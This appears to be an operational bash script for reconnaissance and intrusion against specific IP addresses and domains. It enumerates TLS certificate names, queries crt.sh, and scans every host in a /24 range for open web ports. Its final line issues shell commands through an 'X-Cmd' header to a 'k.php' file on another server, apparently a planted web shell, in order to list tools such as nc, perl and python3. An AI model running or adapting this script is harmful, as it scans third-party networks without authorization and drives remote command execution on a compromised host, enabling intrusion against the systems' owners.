#!/bin/bash
set +e
echo "=== TLS SANs 443"
timeout 15 openssl s_client -connect 145.223.18.198:443 -servername finora.karyadata.com </dev/null 2>/dev/null | openssl x509 -noout -text 2>/dev/null | grep -E 'Subject:|DNS:|Issuer:' | head -10
echo "=== TLS SANs 8003"
timeout 15 openssl s_client -connect 145.223.18.198:8003 -servername x </dev/null 2>/dev/null | openssl x509 -noout -subject -ext subjectAltName 2>/dev/null | head -5
echo "=== crt.sh"
timeout 30 curl -sk "https://crt.sh/?q=karyadata.com&output=json" | head -c 1500
echo
timeout 30 curl -sk "https://crt.sh/?q=metro-dev.xyz&output=json" | head -c 1500
echo
echo "=== /24 quick scan"
for i in $(seq 1 254); do (for p in 80 443 8003; do timeout 1 bash -c "echo >/dev/tcp/145.223.18.$i/$p" 2>/dev/null && echo -n "$i:$p "; done) & done 2>/dev/null | wait; echo
echo "=== cPanel host tooling"
curl -sk -m 40 -H 'Host: test.maninorg.com' -H 'X-Cmd: which python3 python perl nc psql curl php openssl; python3 -V' "https://167.235.12.115/k.php"
